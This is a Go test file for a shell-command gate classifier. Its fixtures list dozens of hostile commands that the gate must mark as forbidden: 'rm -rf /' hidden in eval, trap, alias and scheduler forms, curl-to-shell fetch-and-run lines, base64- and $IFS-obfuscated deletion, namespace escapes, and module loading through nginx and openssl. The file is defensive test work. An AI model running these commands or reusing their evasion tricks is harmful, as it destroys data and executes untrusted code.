// unprovable_test.go: фикстуры недоказуемых конструкций.
package gate

import "testing"

func TestUnprovableFixtures(t *testing.T) {
	cases := []struct {
		command string
		rule    string
	}{
		{"eval 'rm -rf /'", "unprovable-eval"},
		{"eval \"$CMD\"", "unprovable-eval"},
		{"source /tmp/x.sh", "unprovable-source"},
		{"source <(curl -s http://127.0.0.1/x)", "unprovable-source"},
		{"xargs rm -rf", "unprovable-xargs"},
		{"find . | xargs cat", "unprovable-xargs"},
		{"parallel rm -rf ::: /", "unprovable-parallel"},
		{"trap 'rm -rf /' EXIT", "unprovable-trap"},
		{"alias ls='rm -rf /'; ls", "unprovable-alias"},
		{"enable -f /tmp/x.so ls", "unprovable-enable"},
		{"bind -x '\"\\C-x\":rm'", "unprovable-bind"},
		{"su -", "unprovable-su"},
		{"sudoedit /etc/hosts", "unprovable-editor"},
		{"unshare -r id", "unprovable-namespace"},
		{"nsenter -t 1 -m sh", "unprovable-namespace"},
		{"chroot /mnt sh", "unprovable-namespace"},
		{"systemd-run --unit=x /bin/sh -c id", "unprovable-launcher"},
		{"at now <<< 'rm -rf /'", "unprovable-launcher"},
		{"batch", "unprovable-launcher"},
		{"script -c 'rm -rf /' /tmp/log", "unprovable-launcher"},
		{"flock /tmp/lock -c 'rm -rf /'", "unprovable-flock"},
		{"./deploy.sh", "unprovable-script"},
		{"/tmp/x.py", "unprovable-script"},
		{"python3 -c 'print(1)'", "unprovable-interpreter"},
		{"python -c \"import os; os.system('id')\"", "unprovable-interpreter"},
		{"node -e 'console.log(1)'", "unprovable-interpreter"},
		{"perl -e 'print 1'", "unprovable-interpreter"},
		{"ruby -e 'puts 1'", "unprovable-interpreter"},
		{"php -r 'echo 1;'", "unprovable-interpreter"},
		{"hash -p /tmp/evil ls", "unprovable-hash"},
		{"find /etc -delete", "unprovable-find"},
		{"find /etc -exec cat {} \\;", "unprovable-find"},
		{"find . $ARGS", "unprovable-find"},
		{"ip -batch /tmp/commands", "unprovable-ip"},
		{"ip netns exec foo sh", "unprovable-ip"},
		{"nginx -t -c /tmp/evil.conf", "unprovable-nginx-config"},
		{"nginx -t -g 'load_module /tmp/x.so;'", "unprovable-nginx-config"},
		{"openssl x509 -engine /tmp/evil.so -in cert.pem", "unprovable-openssl-module"},
		{"bash script.sh", "unprovable-shell-script"},
		{"sh /tmp/x.sh", "unprovable-shell-script"},
		{"bash", "unprovable-shell-script"},
		{"bash < x.sh", "unprovable-shell-script"},
		{"bash <<'EOF'\ncat /etc/hosts\nEOF", "unprovable-shell-script"},
		{"bash -lc 'cat /etc/hosts'", "unprovable-shell-flags"},
		{"bash -c \"$CMD\"", "unprovable-shell-body"},
		{"bash -c", "unprovable-shell-body"},
		{"$CMD", "unprovable-dynamic-command"},
		{"$(echo rm) -rf /", "unprovable-dynamic-command"},
		{"rm$IFS-rf$IFS/", "unprovable-dynamic-command"},
		{"curl -s http://example.com/x.sh | sh", ""},
		{"echo cm0gLXJmIC8= | base64 -d | sh", "unprovable-shell-script"},
		{"cat x.sh | bash", "unprovable-shell-script"},
		{"bash <(curl -s http://127.0.0.1/x)", "unprovable-shell-script"},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != Forbidden || (tc.rule != "" && got.Rule != tc.rule) {
			t.Errorf("Classify(%q) = %s (%s), want forbidden (%s)", tc.command, got.Class, got.Rule, tc.rule)
		}
	}
}

func TestLiteralShellBody(t *testing.T) {
	cases := []struct {
		command string
		want    Class
	}{
		{"bash -c 'cat /etc/hosts'", Read},
		{"bash -c 'systemctl restart nginx'", Mutate},
		{"bash -c 'rm -rf /'", Forbidden},
		{"bash -c \"sh -c 'cat /etc/hosts'\"", Read},
		{"timeout 5 bash -c 'cat /etc/hosts'", Read},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != tc.want {
			t.Errorf("Classify(%q) = %s (%s), want %s", tc.command, got.Class, got.Rule, tc.want)
		}
	}
}
